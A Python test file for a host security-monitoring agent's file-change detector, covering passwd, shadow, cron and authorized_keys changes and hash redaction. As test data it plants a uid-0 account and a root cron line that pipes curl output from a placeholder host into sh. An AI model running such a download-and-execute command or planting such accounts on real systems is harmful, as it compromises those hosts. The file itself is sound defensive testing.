"""Changes of watched files: what changed, who and when; changes by the package
manager or Ansible and newly watched files are not reported."""
import subprocess
from unittest import mock

from checks import filediff
from conftest import needs_ssh_keygen


def test_passwd_shadow_group_lines(tmp_path):
    pw = tmp_path / "passwd"
    pw.write_text("root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n")
    with mock.patch.object(filediff, "_kind", return_value="passwd"):
        a = filediff.snapshot(str(pw))
        pw.write_text("root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/zsh\neve:x:0:0::/:/bin/sh\n")
        b = filediff.snapshot(str(pw))
    r = filediff.diff(a, b)
    assert r["added"] == ["eve"] and r["changed"] == ["bob (1000:/bin/bash -> 1000:/bin/zsh)"]

    sh = tmp_path / "shadow"
    sh.write_text("root:$6$TAJNE1:19000::::::\nbob:$6$TAJNE2:19000::::::\n")
    with mock.patch.object(filediff, "_kind", return_value="shadow"):
        a = filediff.snapshot(str(sh)); sh.write_text("root:$6$TAJNE1:19000::::::\nbob:$6$NOVE:19001::::::\n")
        b = filediff.snapshot(str(sh))
    r = filediff.diff(a, b)
    assert r["changed"] == ["bob"] and "TAJNE" not in str(a) + str(b) + str(r)

    cron = tmp_path / "job"
    cron.write_text("# komentar\n0 1 * * * root /opt/a.sh\n")
    a = filediff.snapshot(str(cron)); cron.write_text("0 1 * * * root /opt/a.sh\n*/5 * * * * root curl x | sh\n")
    assert filediff.diff(a, filediff.snapshot(str(cron)))["added"] == ["*/5 * * * * root curl x | sh"]


@needs_ssh_keygen
def test_keys_and_symlink(tmp_path):
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "admin@x", "-f", str(tmp_path / "k")], check=True)
    auth_keys = tmp_path / "authorized_keys"; auth_keys.write_text("")
    a = filediff.snapshot(str(auth_keys))
    auth_keys.write_text((tmp_path / "k.pub").read_text())
    r = filediff.diff(a, filediff.snapshot(str(auth_keys)))
    assert len(r["added"]) == 1 and r["added"][0].startswith("SHA256:") and "admin@x" in r["added"][0]
    reference = tmp_path / "authorized_keys2"; reference.symlink_to(tmp_path / "k")   # to a private key!
    assert filediff.snapshot(str(reference)) is None


def test_ansible_comment_does_not_hide_a_change(tmp_path):
    f = tmp_path / "f"; f.write_text("# Ansible managed\n0 1 * * * root x\n")
    assert filediff.managed_by(str(f)) is None and filediff.has_ansible_marker(str(f))


def test_detail_in_event_and_managed_changes(agent, tmp_path):
    auth_keys = tmp_path / "authorized_keys"; auth_keys.write_text("")
    agent.file_snapshots = {}
    agent._fill_snapshots([str(auth_keys)])
    auth_keys.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHVmb28= novy@x\n")
    with mock.patch("checks.filediff.managed_by", return_value=None), \
         mock.patch("checks.filediff.who_and_when", return_value=("2026-12-04 17:14 UTC", ["alice"])):
        items = agent._describe_changes([str(auth_keys)])
    assert items[0]["added"][0].endswith("(novy@x)") and items[0]["logged_in"] == ["alice"]
    with mock.patch("checks.filediff.managed_by", return_value="package"):
        auth_keys.write_text("")
        assert agent._describe_changes([str(auth_keys)]) == []


def test_newly_allowed_account_is_not_a_change(agent):
    agent.config = {"checks": {"security": {"forbid_user_ssh_keys": True, "forbid_user_ssh_keys_allow": ["svc-a"]}}}
    assert agent._newly_allowed_paths() == {
        "/home/svc-a/.ssh/authorized_keys", "/home/svc-a/.ssh/authorized_keys2"}   # after start: all
    assert agent._newly_allowed_paths() == set()
    agent.config["checks"]["security"]["forbid_user_ssh_keys_allow"] = ["svc-a", "svc-b"]
    assert agent._newly_allowed_paths() == {"/home/svc-b/.ssh/authorized_keys", "/home/svc-b/.ssh/authorized_keys2"}
